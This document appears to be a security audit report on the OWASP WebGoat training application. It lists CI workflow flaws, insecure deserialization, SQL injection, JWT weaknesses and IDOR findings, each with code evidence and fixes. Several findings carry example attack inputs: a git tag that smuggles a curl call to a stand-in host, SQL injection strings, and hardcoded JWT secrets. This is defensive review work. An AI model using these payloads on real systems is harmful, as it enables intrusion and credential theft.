
## .github/workflows/build.yml

### [MEDIUM] Missing explicit `permissions` for `GITHUB_TOKEN`
- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-284
- **Evidence**:
```
jobs:
    pre-commit:
```
- **Explanation**: The workflow does not declare a top-level `permissions:` block, so `GITHUB_TOKEN` inherits the repository/organization default token permissions. On `push` to `main` and for PRs, this can grant more repository access than the build needs, increasing the impact if a later step or third-party action is compromised.

### [MEDIUM] Third-party actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: `pre-commit/action@v3.0.1` and `pre-commit-ci/lite-action@v1.2.0` are referenced by mutable version tags. If those tags are moved or the upstream repositories are compromised, the workflow can execute attacker-controlled code in CI with the job’s token and environment. Pinning to full commit SHAs would prevent silent tag retargeting.

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in release workflow
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
...
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `github.ref_name` (the tag name) is interpolated directly into `run:` shell scripts. Git tag names may contain `$`, `(`, `)`, `;`, `&`, `|`, `>`, `<`, `{`, `}`, `!`, `#`, `%`, `@`, `=`, `+`, `,`, `'`, `"`, etc. (only spaces, control chars, `~^:?*[\` and `..` are forbidden). A tag such as `v$(curl evil.example/$(id))` would be expanded by the shell inside the `echo`/`mvn` lines, executing arbitrary commands in the release job. That job holds `contents: write`, the `release` environment, `secrets.GITHUB_TOKEN`, and (in the same job) Docker Hub credentials (`DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN`), so an attacker who can push a tag (or trick a maintainer into pushing one) can exfiltrate those secrets and publish tampered artifacts. The same value is later re-interpolated at line 30 (`-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`) and line 42/68/81, compounding the exposure. The fix is to pass the tag through an environment variable (e.g. `env: TAG: ${{ github.ref_name }}`) and reference `"$TAG"` in the script, or validate the tag against a strict regex (e.g. `^v[0-9]+\.[0-9]+\.[0-9]+$`) before use.

### [MEDIUM] Third-party actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
        - uses: softprops/action-gh-release@v3
...
        - uses: devops-infra/action-commit-push@v1.5.0
...
        - uses: devops-infra/action-pull-request@v1.4.0
...
        - uses: docker/setup-qemu-action@v4.2.0
        - uses: docker/setup-buildx-action@v4
        - uses: docker/login-action@v4.7.0
        - uses: docker/build-push-action@v7.3.0
```
- **Explanation**: All third-party actions are referenced by mutable version tags (`@v3`, `@v1.5.0`, `@v4`, etc.) rather than by immutable commit SHA. A compromised or re-tagged upstream action (or a maintainer account takeover) would silently change the code running in a job that has `contents: write`, `pull-requests: write`, the `release` environment, and Docker Hub credentials, enabling credential theft and tampered release/Docker artifacts. Pinning to full-length commit SHAs (with a comment noting the version) would prevent this.

### [LOW] Broad write permissions and unreviewed release automation
- **File**: `.github/workflows/release.yml:11`
- **CWE**: CWE-732
- **Evidence**:
```
      permissions:
          contents: write
```
```
      permissions:
        contents: write
        pull-requests: write
```
- **Explanation**: The `release` job grants `contents: write` and the `new_version` job additionally grants `pull-requests: write`, both with `GITHUB_TOKEN` used to push to `main` and open PRs. This is broader than strictly necessary for a tag-triggered release (e.g. the release job only needs `contents: write` for the draft release, and the snapshot job could use a narrower scope or a dedicated bot). Combined with the injection above, a compromised tag or action could push commits to `main` and open PRs with write access. Least-privilege scoping and environment protection rules on the `release` environment mitigate this.

## Dockerfile

_No vulnerabilities found._

## pom.xml

_No vulnerabilities found._

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization triggering arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-78 (OS Command Injection)
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: `readObject` executes attacker-controlled `taskAction` via `Runtime.exec` during deserialization. Any endpoint/channel that deserializes a `VulnerableTaskHolder` from untrusted input (e.g., a serialized object from a client, session store, or queue) will run the embedded command. The allowlist is weak: it only requires the string to start with `sleep` or `ping` and be under 22 characters, so commands like `sleep 999999` (resource exhaustion/DoS) or `ping -c 100 10.0.0.1` (internal network probing/SSRF-like behavior) pass the filter. Because `Runtime.exec(String)` tokenizes on whitespace, shell metacharacters are not interpreted, but the allowed commands still execute with attacker-controlled arguments, and the deserialization path itself is a classic insecure-deserialization sink. Impact: remote code execution / denial of service / internal network access triggered simply by supplying a crafted serialized object.

### [HIGH] Deserialization-time side effects with no authentication/authorization check
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:54`
- **CWE**: CWE-269 (Improper Privilege Management) / CWE-502
- **Evidence**:
```java
if (requestedExecutionTime != null
    && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
        || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
  log.debug(this.toString());
  throw new IllegalArgumentException("outdated");
}
```
- **Explanation**: The only guard before command execution is a timestamp check, which is itself attacker-controlled (`requestedExecutionTime` is deserialized from the same untrusted object). An attacker can set the timestamp to a value within the accepted window, defeating the "outdated" check entirely. There is no authentication, integrity check, or signature on the serialized payload, so any party able to deliver a crafted `VulnerableTaskHolder` can cause the command to run. Impact: unauthenticated, attacker-controlled command execution via deserialization.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection means any state-changing request (e.g., POST to /mail, admin actions) can be triggered cross-site by an attacker's page using the victim's authenticated session.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored/compared in plaintext. Anyone with access to the user store (or who can read the encoded form) obtains usable credentials, and authentication provides no protection against credential disclosure.

### [HIGH] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All Spring Actuator endpoints (health, env, beans, mappings, etc.) are reachable without authentication, leaking application configuration, environment variables, and internal state that can be used to attack the application.

### [MEDIUM] Unauthenticated POST to /mail endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: Any unauthenticated client can POST to /mail, allowing arbitrary mail injection/spam into the mailbox and bypassing the intended authenticated-only mail flow.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's default headers removes protections such as X-Content-Type-Options, X-Frame-Options, and CSP, leaving the app vulnerable to clickjacking, MIME-sniffing, and content-injection attacks.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated deletion of all mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The endpoint performs `mailboxRepository.deleteAll()` with no authentication or authorization check and no scoping to the caller's mailbox. Any unauthenticated or low-privilege user can wipe every user's mailbox contents, destroying data belonging to other users.

### [HIGH] Unauthenticated, unvalidated email creation with arbitrary recipient
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-862 (Missing Authorization) / CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The endpoint accepts an arbitrary `Email` from the request body and persists it without verifying the caller's identity or that the recipient matches the authenticated user. An attacker can inject emails into any recipient's mailbox (e.g., spoofing messages to other users), and there is no validation of recipient/subject/body, enabling spam/abuse and tampering with other users' mail.

### [MEDIUM] Mailbox read/count falls back to shared "anonymous" bucket
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:36`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) — weak access control
- **Evidence**:
```
  String username = (null != authentication) ? authentication.getName() : "anonymous";
  ...
  List<Email> emails = mailboxRepository.findByRecipientOrderByTimeDesc(username);
```
- **Explanation**: When no authentication is present, all anonymous callers share the single "anonymous" recipient bucket, and the `/mail` GET handler also marks all of those emails as read and saves them. Any unauthenticated request can read and mutate the shared anonymous mailbox. (The recipient is derived from the session, so cross-user reads via this path are limited, but the anonymous bucket is unauthenticated and writable/readable by anyone.)

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection via unsanitized username in CREATE SCHEMA statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a raw SQL statement. `addUser(String username, String password)` accepts the username from callers without validation, and `createLessonsForUser` is invoked for every newly created user. An attacker who can register/create a user with a crafted username (e.g., containing a `"` and SQL payload) can break out of the quoted identifier and execute arbitrary SQL against the database (e.g., `CREATE SCHEMA "x" authorization dba; <payload>`), leading to unauthorized schema creation, data manipulation, or further compromise. The same unsanitized username is also passed to `flywayLessons.apply(...)`, which may use it in further schema/database operations.

### [MEDIUM] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:47`
- **CWE**: CWE-256
- **Evidence**:
```java
var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: Passwords are persisted as-is (the class javadoc at line 90-92 confirms the app uses `NoOpPasswordEncoder`). Anyone with read access to the user store (or who can query it) can recover all user credentials in cleartext. Note this is a deliberate, documented design choice of the WebGoat training application, so it is reported as a weakness rather than an exploitable flaw in a production context.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via optional security-question checks
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}

if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions
        .get("secQuestion1")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
  return false;
}

// else
return true;
```
- **Explanation**: The checks only reject a question when it is present and wrong. If a question is absent, the check is skipped entirely. Because the size check at line 59 only requires the submitted map to have the same number of entries as the store (2), an attacker can submit `{"secQuestion0": "Dr. Watson", "secQuestion2": "anything"}` — size matches, secQuestion0 is correct, secQuestion1 is absent so its check is skipped — and `verifyAccount` returns `true`, bypassing the account-verification step.

### [MEDIUM] Ignored userId parameter / hardcoded verification identity
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
```
- **Explanation**: The `userId` argument is never used; every verification is performed against the hardcoded `verifyUserId` (1223445) and its stored answers. Any caller can verify any account using the single hardcoded credential set, and the verification result is not bound to the claimed user, undermining the purpose of per-account verification.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string concatenation in password parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The `password_login` request parameter is concatenated directly into the SQL statement instead of being bound as a parameter. An attacker can supply a crafted password (e.g., `x' OR '1'='1` or a UNION/comment payload) to alter the query logic, bypass the intended credential check, and read/extract data from the `challenge_users` table (and potentially beyond). Note the username is constrained to "Larry" by the check at line 39, but the password is fully attacker-controlled, so the injection is still directly exploitable. (Note: this file is part of WebGoat, an intentionally vulnerable training application, so the flaw is by design for the challenge.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [LOW] RSA key generation uses small Fermat-prime public exponents
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-326 (Inadequate Encryption Strength)
- **Evidence**:
```java
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The public exponent is randomly chosen from {3, 5, 17, 257, 65537}. Exponents of 3, 5, 17, and 257 are far below the conventional 65537. If any code path ever uses these keys with raw/unpadded RSA (or with small plaintexts), the small exponent enables textbook-RSA-style recovery of the plaintext (e.g., m = c^e mod n) and related small-exponent attacks. With the current SHA256withRSA usage the padding mitigates this, but the key generation itself is weak and is the lesson's intended weakness.

_No other concrete, exploitable vulnerabilities (injection, XSS, auth/session flaws, hardcoded secrets, insecure deserialization, SSRF, path traversal, open redirect, XXE) are present in this file. Note this is WebGoat training code, which intentionally demonstrates weak cryptography._

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Weak, unsalted MD5 hashing of secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: The secret is hashed with unsalted MD5, which is cryptographically broken and trivially reversible via rainbow tables/brute force. An attacker who obtains the hash (e.g., from the `/crypto/hashing/md5` endpoint) can recover the secret. Note: this is an intentional teaching flaw in the WebGoat training app.

### [LOW] Insecure pseudo-random selection of secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a non-cryptographic PRNG; the selected secret is predictable, weakening the lesson's secret selection. (Same pattern at line 55.) Note: intentional in this training application.

Note: This file is part of OWASP WebGoat, a deliberately vulnerable training application; the weaknesses above are intentional teaching points rather than defects in a production system.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key exposed via unauthenticated endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:39`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
  @RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
  @ResponseBody
  public String getPrivateKey(HttpServletRequest request)
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

    String privateKey = (String) request.getSession().getAttribute("privateKeyString");
    if (privateKey == null) {
      KeyPair keyPair = CryptoUtil.generateKeyPair();
      privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
      request.getSession().setAttribute("privateKeyString", privateKey);
      request.getSession().setAttribute("keyPair", keyPair);
    }
    return privateKey;
  }
```
- **Explanation**: Any unauthenticated caller can hit `/crypto/signing/getprivate` and receive the PEM-encoded RSA private key for the session (and trigger generation of a fresh key pair if none exists). In a real deployment this would allow an attacker to sign arbitrary messages as the legitimate key holder, defeating the entire purpose of the signing scheme. Note: this is the intended behavior of the WebGoat cryptography lesson (a deliberately vulnerable training application), so it is not a defect to fix in the training context — but as a code review finding, the endpoint returns secret key material with no authorization check and no protection beyond session state.

_No other exploitable vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:43`
- **CWE**: CWE-502
- **Evidence**:
```
b64token = token.replace('-', '+').replace('_', '/');

try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is base64-decoded and passed directly to `ObjectInputStream.readObject()` with no allowlist, filter, or type restriction. An attacker can supply a serialized payload that triggers arbitrary code execution during deserialization (e.g., via gadget chains in the classpath). Note: this is the intended, documented behavior of the OWASP WebGoat "Insecure Deserialization" training lesson — the vulnerability is deliberate for educational purposes, not an accidental flaw. In any non-training deployment this pattern must not be used; production code should use a safe serialization format (e.g., JSON/Protobuf) or a strict `ObjectInputFilter` allowlist.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session ID generation enabling session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-340
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are derived from a single static, process-wide counter incremented by 1 plus the current epoch-millisecond timestamp. An attacker who can observe or guess one valid session ID (e.g., via logs, referrer leakage, or by enumerating the counter) can predict subsequent IDs, since the counter is monotonic and the timestamp component is predictable. This allows an attacker to forge or hijack another user's session by presenting a predicted/known session ID, bypassing authentication. Note: this file is part of WebGoat's intentionally vulnerable "hijack session" lesson, so the weakness is by design for training purposes — it must not be used in any real deployment.

### [MEDIUM] Session store not synchronized / unbounded growth risk
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362 (Concurrent Execution using Shared Resource)
- **Evidence**:
```
private Queue<String> sessions = new LinkedList<>();
```
- **Explanation**: `LinkedList` is not thread-safe and is accessed from `authenticate()`/`addSession()` without synchronization. Concurrent requests can corrupt the queue or lose session entries, and the `sessions.contains(...)` check followed by `setAuthenticated(true)` is a non-atomic check-then-act. In a real deployment this could cause inconsistent authentication state; in this training app it is part of the intentionally flawed lesson.

_Note: This code is part of WebGoat, a deliberately vulnerable training application. The weaknesses above are intentional teaching material, not defects to be "fixed" in the lesson itself; they must not be copied into production code._

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — unauthenticated/unauthorized profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
// this is where it starts ... accepting the user submitted ID and assuming it will be the same
// as the logged in userId and not checking for proper authorization
// Except that this is a vulnerable app ... so we will
UserProfile currentUserProfile = new UserProfile(userId);
if (userSubmittedProfile.getUserId() != null
    && !userSubmittedProfile.getUserId().equals(authUserId)) {
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The endpoint accepts an arbitrary `userId` path variable and a request body containing a different `userId`, and applies the submitted `color`/`role` to that profile without verifying that the authenticated user owns or is authorized to modify the target profile. Any authenticated user can overwrite another user's profile attributes (e.g., set `role`/`color`), which in this lesson is used to escalate privileges. Note: this is the intentionally vulnerable WebGoat training lesson (the code comments state the flaw is deliberate), so it is not a defect in a production system — it is the designed exercise. It should not be treated as a real-world finding beyond the training context.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — unauthenticated horizontal access to other user profiles

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint takes a `userId` path variable and returns that user's profile without any authorization check that the authenticated session user is allowed to view it. Any session authenticated as "tom" can request `/IDOR/profile/<any-user-id>` and receive another user's profile data. Note that this is the intentional, by-design flaw of the WebGoat IDOR lesson (the code comments explicitly describe the missing horizontal access control check as the thing the learner is meant to find and fix), so it is not an accidental defect — it is the training target. It should not be treated as a production-ready pattern; in a real application this would expose other users' profile data to any authenticated user.

_Note: This file is part of WebGoat, an intentionally vulnerable training application. The vulnerability above is the designed lesson objective, not an unintended defect._

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing key in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The login password and the HS512 signing key for all JWTs are hardcoded in source and shipped with the application. Anyone with access to the repository or the deployed artifact can forge valid tokens (including `admin`-adjacent claims) and authenticate as the hardcoded user, defeating the entire JWT scheme.

### [HIGH] Refresh token not bound to the user and accepted for expired tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-287
- **Evidence**:
```
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }
...
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
```
- **Explanation**: On an expired token, the endpoint trusts the `user` claim from the expired token and issues a fresh token as long as the presented `refresh_token` exists in the global in-memory list. The refresh token is not associated with the user it was issued to, so any valid refresh token can be redeemed against any expired token to mint new tokens for that user. Refresh tokens also never expire and are stored in a process-local `ArrayList`, so they are valid indefinitely and are not revocable across restarts.

### [MEDIUM] Access token issued without expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69`
- **CWE**: CWE-613
- **Evidence**:
```
      String token =
          Jwts.builder()
              .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
              .setClaims(claims)
              .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
              .compact();
```
- **Explanation**: The access token is built with no `exp` claim (and an `iat` set 10 days in the future), so it never expires. A stolen token remains valid indefinitely, and the future `iat` does not provide any real validity window.

### [MEDIUM] `alg: none` accepted as a success condition in checkout
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:95`
- **CWE**: CWE-347
- **Evidence**:
```
        if ("Tom".equals(user)) {
          if ("none".equals(jwt.getHeader().get("alg"))) {
            return ok(success(this).feedback("jwt-refresh-alg-none").build());
          }
```
- **Explanation**: The endpoint explicitly treats a token whose header declares `alg: none` as a successful/valid result. If the parser accepts such a token, an attacker can craft an unsigned JWT with arbitrary claims (e.g. `user: Tom`) and pass the check, bypassing signature verification entirely.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Weak, predictable JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-330 (Insufficiently Random Values)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC signing key is drawn from a hardcoded list of only five common English words, selected with `java.util.Random` (a non-cryptographic PRNG) and merely base64-encoded (which adds no entropy). An attacker can trivially brute-force the five candidate secrets offline against any captured token, or simply try each candidate to verify a forged token. Once the secret is known, the attacker can mint a valid HS256 token with `username=WebGoat` and `Role` claims, bypassing the `login` check and achieving the lesson's "success" state (i.e., impersonating the privileged user). The secret is also static for the lifetime of the JVM and identical across all tokens issued by the endpoint.

### [MEDIUM] JWT parser does not restrict allowed algorithms
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:63`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_SECRET).parseClaimsJws(token);
```
- **Explanation**: The parser is configured with a signing key but no `setAllowedAlgorithms(...)` restriction, so the algorithm is taken from the token header rather than being pinned to HS256. This leaves the endpoint exposed to algorithm-confusion/downgrade attacks (e.g., attempting tokens signed with a different algorithm or the `none` algorithm) instead of enforcing the expected HS256 signature. The parser should explicitly allow only `SignatureAlgorithm.HS256`.

_Note: This file is part of the deliberately vulnerable WebGoat training application, so these flaws are intentional lesson material; they are reported here as concrete weaknesses in the code as requested._

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a hardcoded, publicly known value (base64 of "victory"). Anyone with access to the source (or the deployed artifact) can forge validly-signed JWTs, including tokens with `admin=true`, bypassing all token-based authorization in this endpoint.

### [HIGH] Substring-based user validation bypasses authorization
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the concatenated string `"TomJerrySylvester"`, and `String.contains` performs substring matching rather than exact membership. Any substring of that string — e.g. `"Tom"`, `"Jerry"`, `"Sylvester"`, or even `"T"` — is accepted as a valid user. The same flaw exists at lines 144 and 180, so an attacker can log in as a "valid" user, view the UserView, and cast votes without being an actual registered user.

### [MEDIUM] Session cookie set without security flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. The token is readable from JavaScript (XSS can exfiltrate it) and is sent over plain HTTP and cross-site requests, increasing exposure of the bearer token.

### [MEDIUM] Admin claim is a string parsed with Boolean.valueOf
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:202`
- **CWE**: CWE-602
- **Evidence**:
```
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
```
- **Explanation**: The `admin` claim is stored as a string (`"false"`) and re-parsed with `Boolean.valueOf`. Because the signing key is hardcoded (see above), an attacker can mint a token with `admin="true"` and pass this check to reset all votes. The string-typed claim also makes the authorization logic fragile and inconsistent with the boolean semantics expected.

_Note: This file is part of WebGoat, a deliberately vulnerable training application; the above are the concrete weaknesses present in the code as written._

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL injection via JWT `kid` header in signing-key lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
